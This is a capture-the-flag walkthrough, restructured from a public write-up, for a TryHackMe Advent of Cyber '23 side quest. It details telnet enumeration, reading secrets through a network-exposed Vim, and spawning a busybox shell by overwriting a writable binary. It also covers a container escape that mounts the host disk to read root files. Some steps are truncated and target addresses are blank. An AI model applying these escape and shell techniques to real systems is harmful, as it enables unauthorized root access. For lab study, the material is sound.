# Frosteau Busy with Vim

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-61ED4A697DDE9C37`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/AdventOfCyber'23-3-frosteau-busy-with-vim.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-3-frosteau-busy-with-vim.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Advent of Cyber '23 — Side Quest 3. Multiple telnet services expose FTP-like file transfer, an interactive Vim session, and eventually a busybox shell — all inside a container that can be escaped to the host. Objectives: Collect four progressive flags Retrieve yetikey3.txt from the host filesystem

## Concept

Advent of Cyber '23 — Side Quest 3. Multiple telnet services expose FTP-like file transfer, an interactive Vim session, and eventually a busybox shell — all inside a container that can be escaped to the host. Objectives: Collect four progressive flags Retrieve yetikey3.txt from the host filesystem

## Objective

Reproduce the documented solution for Frosteau Busy with Vim and recover the flag.

## Prerequisites

- The script from port 8075 indicates flag 2 is in $FLAG2. In Vim on port 8085: Alternative:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Port 8075 — FTP-like service
- Port 8075 — FTP-like service (command 2)
- Flag 1 — Direct download

## Tools

nmap, python, file, docker

## Phases

### analysis: Nmap

Typical ports: The unusual telnet+Vim combination is the core attack surface.

```bash
nmap -sC -sV -p-
```

### analysis: Port 8075 — FTP-like service

Connect via telnet: Available commands: Download flag-2-of-4.sh as well — it hints that flag 2 lives in an environment variable.

```bash
telnet  8075
```

### analysis: Port 8075 — FTP-like service (command 2)

Connect via telnet: Available commands: Download flag-2-of-4.sh as well — it hints that flag 2 lives in an environment variable.

```bash
ls
get flag-1-of-4.txt
quit
```

### flag_recovery: Flag 1 — Direct download

Submit on TryHackMe.

```bash
telnet  8075
get flag-1-of-4.txt
quit
cat flag-1-of-4.txt
```

### flag_recovery: Flag 2 — Environment variable via Vim

The script from port 8075 indicates flag 2 is in $FLAG2. In Vim on port 8085: Alternative:

**Expected:** :echo $FLAG2
...
:e /proc/self/environ

### analysis: Filesystem exploration in Vim

Key paths: /etc/file/busybox — busybox binary /usr/frosty/sh — writable executable shell path /proc/self/environ — confirms container/busybox environment Port 8065 opens after successful exploit

**Expected:** :Ex

### analysis: Method A — Busybox shebang (simplest)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
#!/etc/file/busybox
sh
```

**Expected:** :e /usr/frosty/sh
...
:wq!

### analysis: Method A — Busybox shebang (simplest) (command 2)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
telnet  8065
```

**Expected:** :e /usr/frosty/sh
...
:wq!

### analysis: Method A — Busybox shebang (simplest) (command 3)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
alias bb=/etc/file/busybox
bb cat /root/flag-3-of-4.txt
```

**Expected:** :e /usr/frosty/sh
...
:wq!

### flag_recovery: Flag 4 + yetikey3 — Docker escape to host

From the busybox shell: Mounting the host partition exposes the real /root outside the container.

```bash
bb fdisk -l
# /dev/xvda1 = host root partition

bb mkdir /mnt
bb mount -o rw /dev/xvda1 /mnt
bb ls /mnt/root
bb cat /mnt/root/flag-4-of-4.txt
bb cat /mnt/root/yetikey3.txt
```

## Lessons Learned

- A creative room proving that exposing Vim over the network is equivalent to handing attackers a remote editor with root-adjacent capabilities.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/AdventOfCyber'23-3-frosteau-busy-with-vim.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-3-frosteau-busy-with-vim.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
